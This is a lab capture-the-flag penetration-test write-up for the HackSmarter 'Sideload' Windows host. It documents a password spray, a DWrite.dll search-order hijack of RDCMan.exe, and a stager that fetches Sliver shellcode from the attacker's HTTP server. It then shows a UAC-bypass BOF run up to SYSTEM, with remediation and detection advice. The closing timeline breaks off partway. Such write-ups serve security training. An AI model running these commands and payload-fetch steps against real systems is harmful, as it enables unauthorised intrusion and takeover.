# HackSmarter — Sideload

**OSCP-Style Penetration Test Writeup**

| Field | Value |
|---|---|
| Lab | HackSmarter — Sideload |
| Target IP | `10.1.26.214` |
| Target hostname | `EC2AMAZ-KQH42LS` |
| Operating system | Microsoft Windows Server 2025 Datacenter, Build `10.0.26100`, x64 |
| Attacker host | Kali Linux (`matthew`), VPN interface `tun0` — `10.200.151.219/16` |
| C2 framework | Sliver 1.7.9 (mTLS listener on `10.200.151.219:8443`) |
| Assessment date | 2026-12-25 |
| User flag | `********************************` |
| Root flag | `********************************` |

> **Note on references:** The supplied walkthrough (`https://0xb0b.gitbook.io/writeups/hack-smarter-labs/2026/sideload`) and the lab page (`https://www.hacksmarter.org/courses/04e4e279-8334-410e-bbbb-4b6c254fe39c/take`) were consulted for context but returned no usable readable content (the lab page is an interactive application). Every step documented below was derived directly from testing and from the evidence files saved in this folder.

---

## 1. Executive Summary

The target was a standalone Windows Server 2025 EC2 instance exposing SMB, RDP and RPC. SMB did not require signing and permitted guest authentication. The guest-readable `IT` share contained internal notes, a penetration test report and a copy of Microsoft Remote Desktop Connection Manager (`RDCMan.exe`, version 3.11.0.0, a .NET 8 single-file WinDesktop application).

The penetration test report disclosed a weak password policy (no lockout, passwords built from guessable words plus a year). A targeted 80-candidate spray (16 name/season words × years 2022–2026) against the two accounts enumerated through RID cycling produced valid credentials for `jade.moreno` (`Winter2026`). That user had `READ,WRITE` access to the `IT` share, whereas the guest account had read-only access.

Because `RDCMan.exe` resides on the writable share and is launched repeatedly by a scheduled process, a Windows DLL search-order hijack was possible: the server is relaunched from `C:\IT`, so a malicious `DWrite.dll` planted beside it is loaded before the real system DLL. A `DWrite.dll` proxy was compiled with mingw-w64, exported `DWriteCreateFactory` at ordinal 1, forwarded the export to the genuine `C:\Windows\System32\DWrite.dll`, and spawned a PowerShell downloader from `DllMain`. The downloader fetched a stager over HTTP, which executed Sliver mTLS shellcode in memory and returned a session as `EC2AMAZ-KQH42LS\lewis.hopkins`.

`lewis.hopkins` was a local administrator, but the shell was running with a UAC-filtered medium-integrity token, so Sliver's `getsystem` failed with `Access is denied`. The `SspiUacBypass` BOF from UAC-BOF-Bonanza (executed through the Sliver `coff-loader` extension) forged a loopback network-authentication token and used `CreateSvcRpc` to create a temporary service running `C:\IT\sspi_payload.exe` as `SYSTEM`. The resulting SYSTEM session read the root flag.

**Attack chain in one line:** guest SMB read → report disclosure → password spray → write access to `IT` → `DWrite.dll` search-order hijack of `RDCMan.exe` → stager → Sliver session → user flag → `SspiUacBypass` BOF → SYSTEM → root flag.

---

## 2. Scope and Objective

- **Target:** `10.1.26.214`
- **Objective:** obtain the user flag (`C:\Users\lewis.hopkins\Desktop\user.txt`) and the root flag (`C:\Users\Administrator\Desktop\root.txt`).
- **Access:** connected to the lab VPN via `tun0` (`10.200.151.219/16`). All testing was performed in the context of the authorized HackSmarter lab.
- **Working directory (attacker):** `~/HackSmarter/sideload`

---

## 3. Reconnaissance

### 3.1 Host reachability

The target responded over the VPN with 40–90 ms of latency (observed in nmap results). Because the target is a Windows host behind the lab network, scans used `-Pn` to skip host discovery and avoid ICMP dependence.

### 3.2 Port scanning

Initial targeted scan:

```bash
nmap --privileged -Pn -p 22,80,135,139,443,445,3389,5985,5986,8000,8080,1433,3306,27017 \
     -oN quick_ports.nmap 10.1.26.214
```

**Result (`quick_ports.nmap`):**

| Port | State | Service |
|---|---|---|
| 135/tcp | open | msrpc |
| 139/tcp | open | netbios-ssn |
| 445/tcp | open | microsoft-ds |
| 3389/tcp | open | ms-wbt-server |
| 22, 80, 443, 5985, 5986, 8000, 8080, 1433, 3306, 27017 | filtered | — |

A full TCP scan was attempted:

```bash
nmap --privileged -Pn -p- --min-rate 1500 -T4 --max-retries 2 -oN allports.nmap 10.1.26.214
```

This returned `All 65535 scanned ports ... are in ignored states. Not shown: 65535 filtered tcp ports (no-response)`, which was inconsistent with the first scan. A concurrent service/script scan (`full_scan.nmap`) also saw 445 and 49669 as filtered. Re-running a targeted scan after the aggressive attempts showed all services reachable, indicating **intermittent filtering/rate limiting** on the target rather than closed ports. The clean, final service scan is `enum_services.nmap`, run at 04:27:52:

```bash
nmap --privileged -Pn -sV -p 135,139,445,3389,49669 -oN enum_services.nmap 10.1.26.214
```

| Port | State | Service | Version |
|---|---|---|---|
| 135/tcp | open | msrpc | Microsoft Windows RPC |
| 139/tcp | open | netbios-ssn | — |
| 445/tcp | open | microsoft-ds? | — |
| 3389/tcp | open | ms-wbt-server | Microsoft Terminal Services |
| 49669/tcp | open | msrpc | Microsoft Windows RPC |

Port 49669 is a dynamic RPC endpoint ancillary to the Windows RPC services. No web, LDAP, WinRM, database or other application ports were exposed.

### 3.3 OS and host fingerprint

```bash
nxc smb 10.1.26.214 -u guest -p '' --shares
```

Banner:

```text
SMB  10.1.26.214  445  EC2AMAZ-KQH42LS  [*] Windows 11 / Server 2025 Build 26100 x64
     (name:EC2AMAZ-KQH42LS) (domain:EC2AMAZ-KQH42LS) (signing:False) (SMBv1:False)
```

Later host enumeration confirmed:

- Host name: `EC2AMAZ-KQH42LS`
- OS: Microsoft Windows Server 2025 Datacenter, `10.0.26100` Build 26100
- System type: x64-based PC, Amazon EC2 `t3.medium`, 3,920 MB RAM
- Configuration: Standalone Server, `WORKGROUP`
- Hotfixes: KB5049622, KB5053598, KB5052915

**Key observations:** SMB signing disabled, SMBv1 disabled, guest authentication allowed.

---

## 4. SMB Enumeration

### 4.1 Guest session and shares

The SMB guest session was accepted:

```text
SMB  10.1.26.214  445  EC2AMAZ-KQH42LS  [+] EC2AMAZ-KQH42LS\guest:
```

Share enumeration as `guest` (`nxc_guest_shares.txt`):

| Share | Permissions (guest) | Type | Remark |
|---|---|---|---|
| `ADMIN$` | — | DISKTREE | Remote Admin |
| `C$` | — | DISKTREE | Default share |
| `IPC$` | READ | IPC | Remote IPC |
| `IT` | **READ** | DISKTREE | — |

The `IT` share was readable without credentials. (Local `smbmap` crashed due to a missing Python `pkg_resources` module, so `smbclient` and `nxc` were used instead.)

### 4.2 Share contents

Listing of `\\10.1.26.214\IT` (`share_guest/it_listing.txt`):

| Name | Size (bytes) | Modified |
|---|---|---|
| `Eula.txt` | 7,490 | 2026-01-07 |
| `notes.txt` | 72 | 2026-01-11 |
| `Penetration Test Results.pdf` | 100,504 | 2026-04-01 |
| `RDCMan.exe` | 68,646,272 | 2026-01-07 |

The files were downloaded to the working directory with `smbclient`:

```bash
smbclient //10.1.26.214/IT -N -c 'get notes.txt; get "Penetration Test Results.pdf"; get RDCMan.exe; get Eula.txt'
```

**`notes.txt`** (exactly, no trailing newline):

```text
Remote into the computers of Finance department to fix serial key issues
```

**`Penetration Test Results.pdf`** (`pentest_report.txt`) — a Darkairos Security report by "Ryler Tamsbey" with the following findings:

| Finding | Description | Impact |
|---|---|---|
| Weak Password Policy | No account lockout after bruteforce attempt; using guessable words + year combination as passwords | Critical |
| Overly permissive file shares | Guest account and employees have access to sensitive documents from leadership and other departments | High |
| Legacy computer account with GenericWrite ACL on Domain Controller | Performed Resource-based Constrained Delegation attack to compromise the Domain | Critical |
| LDAP signing is not enforced | Allows Privilege Escalation through KrbRelay | High |
| Unpatched local MongoDB database | Vulnerable to MongoBleed | Critical |

The second and first findings directly shaped the attack path: valid usernames could be attacked with a small word-plus-year list without lockout risk, and the `IT` share was a likely place to find an exploitable binary.

### 4.3 User enumeration (RID cycling)

```bash
nxc smb 10.1.26.214 -u guest -p '' --rid-brute
```

Enumerated principals (`nxc_guest_rid.txt`):

| RID | Name | Type |
|---|---|---|
| 500 | `Administrator` | User |
| 501 | `Guest` | User |
| 503 | `DefaultAccount` | User |
| 504 | `WDAGUtilityAccount` | User |
| 513 | `None` | Group |
| 1000 | `jade.moreno` | User |
| 1002 | `lewis.hopkins` | User |

The two non-default accounts were `jade.moreno` and `lewis.hopkins`.

### 4.4 RDP enumeration

```bash
nxc rdp 10.1.26.214
```

```text
RDP  10.1.26.214  3389  EC2AMAZ-KQH42LS  [*] Windows 11 / Server 2025 Build 26100
     (name:EC2AMAZ-KQH42LS) (domain:EC2AMAZ-KQH42LS) (nla:True)
```

Nmap `rdp-ntlm-info` / `rdp-enum-encryption` partially errored (`rdp-enum-encryption: attempt to call a table value`) but service detection identified `ms-wbt-server Microsoft Terminal Services`. RDP was not required for the intrusion.

---

## 5. Initial Access — Password Spray and DLL Sideloading

### 5.1 Password spray

Based on the report's weak password policy, an 80-candidate wordlist was generated from 16 base words (`jade`, `moreno`, `lewis`, `hopkins`, `Jade`, `Moreno`, `Lewis`, `Hopkins`, `Spring`, `Summer`, `Autumn`, `Winter`, and their lowercase forms) combined with the years 2022–2025 × 2026 (`base.txt` × `year.txt`). No lockout was observed during the spray.

```bash
nxc smb 10.1.26.214 -u users.txt -p combined.txt --continue-on-success
```

**Hit (`nxc_bruteforce.txt`, line 160):**

```text
SMB  10.1.26.214  445  EC2AMAZ-KQH42LS  [+] EC2AMAZ-KQH42LS\jade.moreno:Winter2026
SMB  10.1.26.214  445  EC2AMAZ-KQH42LS  [-] EC2AMAZ-KQH42LS\lewis.hopkins:Winter2026 STATUS_LOGON_FAILURE
```

Valid credentials: **`jade.moreno:Winter2026`**.

### 5.2 Validating write access

Share permissions as `jade.moreno` (`nxc_jade_shares.txt`):

| Share | Permissions |
|---|---|
| `IPC$` | READ |
| `IT` | **READ,WRITE** |

Upload test:

```bash
smbclient //10.1.26.214/IT -U jade.moreno%Winter2026 -c 'put writetest.txt writetest_jade.txt; ls'
```

The upload succeeded (`writetest_jade.txt`, 11 bytes), confirming that `jade.moreno` could write attacker-controlled files next to `RDCMan.exe` inside `C:\IT`.

### 5.3 Analysis of `RDCMan.exe`

| Property | Value |
|---|---|
| Size | 68,646,272 bytes |
| SHA-256 | `966952d678a8eb7254cf7c024ece8bc47e05a89c760f994db92f5a4309688b25` |
| PE type | PE32+ executable for MS Windows 6.00 (GUI), x86-64, 10 sections |
| Product | Remote Desktop Connection Manager |
| Company | Microsoft |
| File / Product version | 3.11.0.0 |
| Internal name / original filename | `RDCMan.dll` |
| Bundle type | .NET 8 single-file WinDesktop bundle (`.NETCoreApp,Version=v8.0/win-x64`) |
| Runtime pack | `runtimepack.Microsoft.WindowsDesktop.App.Runtime.win-x64` `8.0.20` |
| Bundled assemblies | `RDCMan.dll`, `DirectWriteForwarder.dll`, `PresentationNative_cor3.dll`, runtime files |

**Sideloading rationale:**

- `RDCMan.exe` is a self-contained .NET 8 WinDesktop/WPF application. Its managed WPF stack includes `DirectWriteForwarder.dll`, which P/Invokes the native OS component `DWrite.dll` (`C:\Windows\System32\DWrite.dll`). Because `DWrite.dll` is a Windows system library, it is not carried inside the single-file application bundle; it is resolved through the normal Windows DLL search order.
- The share is not read-only by default and is writable by the compromised domain user. The application is run directly from `C:\IT` (share `IT`).
- Per Windows DLL search order, the **application directory** is searched before `System32` for non-KnownDLL dependencies. Placing `DWrite.dll` in the same directory as `RDCMan.exe` therefore causes the application to load the attacker's DLL instead of the system one.
- The account `jade.moreno`, obtained by spraying, provided exactly the write access required to plant the DLL.

No Procmon tracing was available on the target, so the load was validated behaviorally: HTTP callbacks from the target occurred on the same cadence as the periodic `RDCMan.exe` launches, and stopped when the DLL was removed. This confirms the sideload with high confidence, though the exact loader call was not directly instrumented.

### 5.4 Payload development

All payload sources and binaries are retained under `payload/`.

#### 5.4.1 Proxy DLL — `DWrite.dll`

- Written in C++ (`payload/dwrite_proxy.cpp`), compiled with mingw-w64 as x64 DLL (`payload/DWrite.dll`, 89,866 bytes, SHA-256 `ac09436cec5806beb9d8c43671b2f795fa440b46dd41c13a3531d4ecee8bdc8f`).
- Export definition (`payload/dwrite.def`): exports `DWriteCreateFactory` at **ordinal 1**, matching the real DLL's export so the application's import resolves correctly.
- At load time, the proxy resolves the genuine `C:\Windows\System32\DWrite.dll` and forwards `DWriteCreateFactory` to it, preserving normal application behavior.
- From `DllMain`, it creates a thread that starts a hidden PowerShell command to download and execute the stager from the attacker's HTTP server. (Starting a process from `DllMain` is not best practice; it was used here only because the DLL had to act before the application's own initialization finished, and it worked reliably.)

#### 5.4.2 HTTP stager — `stager.exe`

- C++ WinHTTP downloader (`payload/stager.cpp`), compiled x64 GUI so no console window appears (`payload/stager.exe`, 611,595 bytes, SHA-256 `ae6c1d0c2aa2402babcfb2ff49585b249cd583b41c420646583f9f4e2ff837a6`).
- On execution: downloads `http://10.200.151.219:8000/shellcode.bin`, allocates memory, copies the buffer, and executes it in a new thread.

#### 5.4.3 Sliver shellcode — `shellcode.bin`

- Generated from the Sliver 1.7.9 daemon for the mTLS listener on `10.200.151.219:8443` (`windows/amd64`), with symbol obfuscation enabled and saved as raw shellcode.
- Resulting file: 16,293,984 bytes, SHA-256 `0ce44c9f7ee3203714eb95ed96b9979910ad95293f6aa03356310cf6da76867c`.

#### 5.4.4 Delivery infrastructure

- `python3 -m http.server 8000 --bind 10.200.151.219` served the `payload/` directory; all requests were logged to `http_server.log`.
- Sliver server daemon ran locally (`sliver-server daemon --lhost 127.0.0.1 --lport 31337`), driven with `sliver-client --config tools/matthew.cfg --rc <script>` because the PTY console did not accept input.
- mTLS listener on `10.200.151.219:8443`.

### 5.5 Delivery and execution

1. **Planted the DLL** as `jade.moreno` via SMB:

   ```bash
   smbclient //10.1.26.214/IT -U jade.moreno%Winter2026 -c 'put payload/DWrite.dll DWrite.dll'
   ```

   (Forward-slash source paths were required; backslash paths failed in the smbclient command parser.) The write was recorded at 04:18:01 local time. Note: an initial attempt to overwrite the DLL after RDCMan had loaded it failed with `NT_STATUS_SHARING_VIOLATION`; rebuilding the HTTP-served stager was easier than replacing the loaded DLL mid-run.

2. **Trigger:** the target periodically launches `RDCMan.exe` from `C:\IT`. Each launch loads the DLL from the application directory. The HTTP server log shows repeated requests from `10.1.26.214` at roughly two-minute intervals:

   ```text
   10.1.26.214 - - [25/Dec/2026 04:18:49] "GET /stager.exe HTTP/1.1" 200 -
   10.1.26.214 - - [25/Dec/2026 04:18:52] "GET /shellcode.bin HTTP/1.1" 200 -
   10.1.26.214 - - [25/Dec/2026 04:20:49] "GET /stager.exe HTTP/1.1" 200 -
   10.1.26.214 - - [25/Dec/2026 04:22:49] "GET /stager.exe HTTP/1.1" 200 -
   10.1.26.214 - - [25/Dec/2026 04:22:50] "GET /shellcode.bin HTTP/1.1" 200 -
   10.1.26.214 - - [25/Dec/2026 04:26:50] "GET /shellcode.bin HTTP/1.1" 200 -
   ```

3. **Troubleshooting the first shellcode run.** The first stager allocated `PAGE_READWRITE` memory, copied the shellcode, and called `VirtualProtect(..., PAGE_EXECUTE_READ)`. A diagnostic build reported progress to nonexistent `/diag/*` paths so each stage could be seen in the HTTP log (404 entries were expected). The beacons reached `/diag/pre_exec` and then stopped, indicating the shellcode crashed as soon as it began executing in non-writable executable memory (Sliver shellcode needs a writable/executable region for its runtime state). The stager was rebuilt to allocate `PAGE_EXECUTE_READWRITE` and execute directly.

4. **Successful session.** After the rebuilt stager was served at 04:22:49–04:22:50, the Sliver session was established at **04:22:56** (first contact), with the process running as `wupdate.exe` in the user's temp directory.

### 5.6 Initial shell and user flag

First Sliver session (`tools/sessions2.out`):

```text
ID        Name      Transport  Remote Address     Hostname          Username       Process (PID)                                                 Integrity  Operating System
877eb41f  HIGH_FEN  mtls       10.1.26.214:49970  EC2AMAZ-KQH42LS   lewis.hopkins   C:\Users\LEWIS~1.HOP\AppData\Local\Temp\wupdate.exe (4492)      Medium     windows/amd64
```

The session ran as `EC2AMAZ-KQH42LS\lewis.hopkins` at medium integrity.

Reading the user desktop (`tools/user_flag.out`):

```text
Supplied pattern C:/Users/lewis.hopkins/Desktop/user.txt matched file C:\Users\lewis.hopkins\Desktop\user.txt

********************************
```

**User flag:** `********************************`

Additional RDCMan relaunches produced additional sessions (`8d03178e`, process PID 5988; `a7ae05c8`, process PID 6824), all as `lewis.hopkins` in `wupdate.exe`.

---

## 6. Privilege Escalation

### 6.1 Local situational awareness

`whoami /all` over the Sliver session (`tools/whoami_direct.out`) showed:

```text
User Name                     SID
============================= ==============================================
ec2amaz-kqh42ls\lewis.hopkins S-1-5-21-1147815528-3029576783-508875911-1002

GROUP INFORMATION
-----------------
Group Name                                                    Type             SID          Attributes
============================================================= ================ ============ ==================================================
Everyone                                                      Well-known group S-1-1-0      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Local account and member of Administrators group Well-known group S-1-5-114    Group used for deny only
BUILTIN\Administrators                                        Alias            S-1-5-32-544 Group used for deny only
BUILTIN\Users                                                 Alias            S-1-5-32-545 Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\INTERACTIVE                                      Well-known group S-1-5-4      Mandatory group, Enabled by default, Enabled group
CONSOLE LOGON                                                 Well-known group S-1-2-1      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users                              Well-known group S-1-5-11     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization                                Well-known group S-1-5-15     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Local account                                    Well-known group S-1-5-113    Mandatory group, Enabled by default, Enabled group
LOCAL                                                         Well-known group S-1-2-0      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NTLM Authentication                              Well-known group S-1-5-64-10  Mandatory group, Enabled by default, Enabled group
Mandatory Label\Medium Mandatory Level                        Label            S-1-16-8192

PRIVILEGES INFORMATION
----------------------
Privilege Name                Description                    State
============================= ============================== ========
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Disabled
```

Other enumeration results:

- `net localgroup administrators`: `Administrator`, `lewis.hopkins` — the user is a local administrator.
- UAC registry values (`tools/extra_enum2.out`):
  - `EnableLUA` = `0x1`
  - `ConsentPromptBehaviorAdmin` = `0x2`
  - `DisableRealtimeMonitoring` = `0x0`
- Defender: `WinDefend` service `RUNNING`; `DisableRealtimeMonitoring = 0x0`.
- `systeminfo`: `App Control for Business policy: Enforced`.
- The shell token is a UAC split token: `BUILTIN\Administrators` and `S-1-5-114` are present but marked **"Group used for deny only"**, and the integrity level is **Medium** — so despite group membership, the process cannot perform administrative actions.

### 6.2 Why Sliver `getsystem` failed

The built-in Sliver `getsystem` command returned:

```text
[!] Access is denied.
```

The medium-integrity filtered token lacked the privileges Sliver's impersonation techniques require (e.g., `SeDebugPrivilege` / `SeImpersonatePrivilege` are not present in the token output above), and the UAC split token prevented administrative operations. A UAC bypass was required to elevate the administrator token, after which the privilege boundary to `SYSTEM` could be crossed.

### 6.3 UAC bypass using `SspiUacBypass` BOF

The `SspiUacBypass` BOF (by `@splinter_code`, using `CreateSvcRpc` by `@x86matthew`) from the `UAC-BOF-Bonanza` repository (`tools/UAC-BOF-Bonanza`) was used.

Preparation steps:

1. Installed the Sliver COFF loader extension:

   ```text
   [*] Downloading extension ...
   [*] Installing extension 'coff-loader' (v1.0.16) ...
   ```

2. Loaded the `SspiUacBypass` BOF:

   ```text
   [*] Added SspiUacBypass command: Perform UAC bypass via SSPI Datagram Contexts
   ```

3. Uploaded a Sliver mTLS implant (`C:/IT/sspi_payload.exe`) to the writable `IT` share. This implant would be launched by the temporary service as `SYSTEM`.

4. Executed the BOF over session `877eb41f`:

   ```text
   SspiUacBypass --file_to_execute C:/IT/sspi_payload.exe
   ```

   The BOF argument selector required the flag form `--file_to_execute`; positional arguments returned `required arguments file_to_execute were not provided`.

**BOF output (`tools/run_sspi_flag.out`):**

```text
SspiUacBypass - Bypassing UAC with SSPI Datagram Contexts
by @splinter_code

Forging a token from a fake Network Authentication through Datagram Contexts
Network Authentication token forged correctly, handle --> 0x28c
Forged Token Session ID set to 0. Older Win version detected, lsasrv!LsapApplyLoopbackSessionId probably not present here...
Bypass Success! Now impersonating the forged token... Loopback network auth should be seen as elevated now
Invoking CreateSvcRpc (by @x86matthew)
Connecting to \\127.0.0.1\pipe\ntsvcs RPC pipe
Opening service manager...
Creating temporary service...
Executing 'C:/IT/sspi_payload.exe' as SYSTEM user...
Deleting temporary service...
Finished
```

Mechanism, in brief: the BOF forges a network-authentication token via SSPI datagram contexts / loopback NTLM so the process impersonates an elevated token, then uses the `ntsvcs` RPC interface to create a temporary service that executes the supplied binary as `SYSTEM`. The temporary service was deleted immediately after execution.

### 6.4 SYSTEM shell and root flag

A second Sliver session appeared (`tools/sessions2.out`):

```text
ID        Name      Transport  Remote Address     Hostname          Username                    Process (PID)                    Integrity  Operating System
4efd1908  HIGH_FEN  mtls       10.1.26.214:49998  EC2AMAZ-KQH42LS   WORKGROUP\EC2AMAZ-KQH42LS$  C:\IT\sspi_payload.exe (5716)     -         windows/amd64
```

The account shown is the machine account because the session process was created by the service control manager; `whoami` in that session confirmed the token is `NT AUTHORITY\SYSTEM`.

Reading the Administrator desktop (`tools/root_flag.out`):

```text
Supplied pattern C:/Users/Administrator/Desktop/root.txt matched file C:\Users\Administrator\Desktop\root.txt

********************************
```

**Root flag:** `********************************`

---

## 7. Flags

| Flag | Path | Value |
|---|---|---|
| User | `C:\Users\lewis.hopkins\Desktop\user.txt` | `********************************` |
| Root | `C:\Users\Administrator\Desktop\root.txt` | `********************************` |

---

## 8. MITRE ATT&CK Mapping

| Tactic | Technique | Activity |
|---|---|---|
| Reconnaissance | T1595 Active Scanning | Nmap port and service scans (`quick_ports.nmap`, `enum_services.nmap`) |
| Discovery | T1046 Network Service Discovery | Service/version scanning on TCP 135/139/445/3389/49669 |
| Discovery | T1135 Network Share Discovery | SMB share enumeration with `nxc` |
| Discovery | T1087.001 Local Account Discovery | RID brute enumeration of local accounts |
| Credential Access | T1110.003 Password Spraying | 80-candidate word+year spray; `jade.moreno:Winter2026` |
| Initial Access | T1078 Valid Accounts | SMB logon as `jade.moreno` |
| Execution | T1574.001 DLL Search Order Hijacking | `DWrite.dll` planted beside `RDCMan.exe` in `C:\IT` |
| Execution | T1059.001 PowerShell | PowerShell downloader launched from `DWrite.dll` |
| Command & Control | T1105 Ingress Tool Transfer | HTTP download of `stager.exe` and `shellcode.bin` from `10.200.151.219:8000` |
| Execution | T1620 Reflective Code Loading | Sliver mTLS shellcode executed in memory by `stager.exe` |
| Defense Evasion | T1548.002 Bypass User Account Control | `SspiUacBypass` BOF (forged SSPI token + `CreateSvcRpc`) |
| Privilege Escalation | T1134 Access Token Manipulation | Forged loopback network authentication token |
| Execution | T1569.002 Service Execution | Temporary service created via `ntsvcs` RPC running `sspi_payload.exe` as SYSTEM |
| Command & Control | T1071.001 Application Layer Protocol: Web Protocols | mTLS Command & Control over TCP 8443; HTTP staging over 8000 |

---

## 9. Remediation Recommendations

1. **Disable guest SMB access and restrict share ACLs.**
   - Remove anonymous/guest read access entirely.
   - Apply least privilege to the `IT` share: only IT staff should have write access; ordinary domain users should not.
   - Do not store pentest reports, internal notes or sensitive documents on broadly readable shares.

2. **Enforce SMB signing** (and require SMB3 encryption where feasible) on all SMB servers and clients to prevent relay and tampering attacks.

3. **Fix the password policy.**
   - Enforce account lockout thresholds and observation windows.
   - Block predictable seasonal+year passwords via a custom banned-password list or a breach-correlated password policy.
   - Enforce strong, unique passphrases and MFA for privileged accounts.

4. **Harden the application directory and DLL loading.**
   - Never run admin tools from a user-writable directory. Move `RDCMan.exe` to a read-only, administrator-only location (e.g., `C:\Program Files\...`) if it must be used.
   - Configure application-specific safe DLL search (`SetDefaultDllDirectories(LOAD_LIBRARY_SEARCH_SYSTEM32)`) or ship/load dependencies with absolute paths where supported.
   - Use WDAC/App Control for Business policies that actually block unsigned DLLs loading from user-writable paths; verify the policy's rules cover this scenario (systeminfo reported an enforced App Control policy, yet the unsigned `DWrite.dll` loaded from `C:\IT`).
   - Monitor Sysmon Event ID 7 (image loaded) for `dwrite.dll` loaded from paths outside `System32`.

5. **Remove unnecessary local administrator rights.**
   - `lewis.hopkins` was a local administrator; if the role does not require it, remove from `Administrators`.
   - Use LAPS for local administrator passwords.

6. **Strengthen UAC configuration.**
   - Require credentials (`ConsentPromptBehaviorAdmin = 1` or `PromptForCredentials`) rather than consent, or use `ConsentPromptBehaviorAdmin = 2` with additional mitigations (Credential Guard, admin-protection options where available).
   - Note that the `SspiUacBypass` technique abused loopback SSPI token behavior; keep Windows fully patched and review mitigations for loopback token elevation.

7. **Patch and maintain.**
   - Patch/upgrade the local MongoDB instance noted in the pentest report and address the other reported findings (LDAP signing, legacy computer-account ACLs, RBCD exposure).

8. **Detection opportunities:**
   - `RDCMan.exe` spawning `powershell.exe` or one of the unsigned executables in `%TEMP%` (Sysmon Event ID 1).
   - Unsigned `dwrite.dll` in a non-system path loaded by a signed Microsoft binary (Sysmon Event ID 7).
   - HTTP downloads of `.exe`/`.bin` from an internal IP on port 8000 and outbound TCP 8443 from a user workstation.
   - Temporary service creation via `svcctl`/`ntsvcs` RPC shortly after a UAC prompt or admin tool process, and service binaries under a file share such as `C:\IT`.
   - New local-admin service executions named `sspi_payload.exe`, `stager.exe`, `wupdate.exe`.

---

## 10. Cleanup and Artifact Removal

**On the target:**

- Killed the running RDCMan instances (12) and `wupdate.exe` processes through the SYSTEM session using `taskkill.exe`.
- Deleted planted test artifacts from `C:\IT` via the SYSTEM session:
  - `C:\IT\DWrite.dll`
  - `C:\IT\dwtest.txt`
  - `C:\IT\writetest_jade.txt`
- Uploaded `cleaner.exe` to remove locked/implant files after the sessions were terminated. The cleaner removed itself.
- **Residual:** `C:\IT\sspi_payload.exe` could not be deleted because the SMB delete as `jade.moreno` returned `NT_STATUS_ACCESS_DENIED` (NTFS ACL), and the file was still present after session termination. Its process (PID 5716) was killed, so the binary is inert; the cleanup limitation is documented here.
- Original share files (`RDCMan.exe`, `Eula.txt`, `notes.txt`, `Penetration Test Results.pdf`) were left untouched.

**On the attacker host:**

- All Sliver sessions were killed (`sessions -K`); the Sliver daemon, the HTTP server on port 8000, and the `dumpcap` capture were stopped. Ports `8000`, `8443`, and `31337` were confirmed closed.
- `traffic.pcap` and the HTTP server log were retained as evidence.
- Per the task instructions, all `.png`, `.jpg`, and `.jpeg` files in `~/HackSmarter/sideload` were checked and removed; **none were present** before completion.

---

## 11. Limitations and Notes

- The supplied GitBook writeup and HackSmarter lab page returned no readable content for extraction; the chain above was developed from the observed target data rather than the supplied walkthrough.
- Aggressive scanning caused intermittent port filtering; the final clean `enum_services.nmap` scan is the authoritative service list. The initial `allports.nmap` shows all ports filtered due to this transient behavior.
- `smbmap` was unusable locally due to `ModuleNotFoundError: No module named 'pkg_resources'`; `smbclient` and NetExec (`nxc`) were used instead.
- `RDCMan.exe`'s sideloading was confirmed by behavioral evidence (target HTTP fetches aligned with RDCMan's ~2-minute relaunch cycle, and Sliver session creation); no Procmon trace or loader log was captured on the target.
- The first stager version (RW allocation followed by VirtualProtect RX) caused the shellcode to crash at `pre_exec`; changing to `PAGE_EXECUTE_READWRITE` resolved the issue. This is documented because it demonstrates the diagnostic process rather than hiding the failed attempt.
- Sliver's PTY console did not accept input via the automation harness, so `sliver-client --rc` scripts were used for the entire C2 interaction.
- RDP was not used beyond enumeration; NLA was enabled.

---

## 12. Evidence Index

All files are in `~/HackSmarter/sideload/`.

| Category | Files |
|---|---|
| Recon / scans | `quick_ports.nmap`, `allports.nmap`, `full_scan.nmap`, `full_scan.log`, `enum_services.nmap`, `rdp_enum.nmap`, `rdp_enum.log` |
| SMB / RDP enumeration | `nxc_guest_shares.txt`, `nxc_guest_rid.txt`, `nxc_jade_shares.txt`, `nxc_rdp_info.txt`, `nxc_bruteforce.txt`, `smbmap_guest.txt`, `users.txt`, `base.txt`, `year.txt`, `combined.txt`, `write_test_jade.txt` |
| Share downloads | `Eula.txt`, `notes.txt`, `Penetration Test Results.pdf`, `pentest_report.txt`, `RDCMan.exe`, `share_guest/it_listing.txt` |
| Payload sources and binaries | `payload/dwrite_proxy.cpp`, `payload/dwrite.def`, `payload/DWrite.dll`, `payload/stager.cpp`, `payload/stager_diag.cpp`, `payload/stager.exe`, `payload/stager_first.exe`, `payload/shellcode.bin`, `payload/cleaner.cpp`, `payload/cleaner.exe`, `shellcode.bin` |
| C2 tooling and transcripts | `tools/matthew.cfg`, `tools/sessions.out`, `tools/sessions2.out`, `tools/user_flag.out`, `tools/root_flag.out`, `tools/run_sspi_flag.out`, `tools/whoami_direct.out`, `tools/extra_enum.out`, `tools/extra_enum2.out`, `tools/gen_shellcode.out`, `tools/start_mtls.out`, `tools/armory_coff.out`, `tools/load_ext.out`, `tools/try_getsystem.out` |
| UAC bypass source | `tools/UAC-BOF-Bonanza/` (SspiUacBypass BOF built to `SspiUacBypass/bin/SspiUacBypassBOF.o`) |
| Network / logs | `http_server.log`, `traffic.pcap`, `dumpcap.log`, `tcpdump_target.log`, `sliver_daemon.log` |
| Results | `flags.txt`, `HackSmarter-Sideload-Writeup.md` |

**Hashes:**

| File | SHA-256 |
|---|---|
| `RDCMan.exe` | `966952d678a8eb7254cf7c024ece8bc47e05a89c760f994db92f5a4309688b25` |
| `payload/DWrite.dll` | `ac09436cec5806beb9d8c43671b2f795fa440b46dd41c13a3531d4ecee8bdc8f` |
| `payload/stager.exe` | `ae6c1d0c2aa2402babcfb2ff49585b249cd583b41c420646583f9f4e2ff837a6` |
| `payload/shellcode.bin` | `0ce44c9f7ee3203714eb95ed96b9979910ad95293f6aa03356310cf6da76867c` |

---

## 13. Timeline

Times are attacker local time (EST, UTC−5), 2026-12-25.

| Time | Event |
|---|---|
| 04:01:07 | Initial targeted Nmap scan — discovered 135, 139, 445, 3389 open |
| 04:01:37 | Scripted/full scan attempt — intermittent filtering observed |
| 04:02:10 | Full TCP scan — all ports reported filtered (rate-limit noise) |
| 04:09:53 | RDP enumeration (`nxc`, Nmap `rdp-*` scripts) |
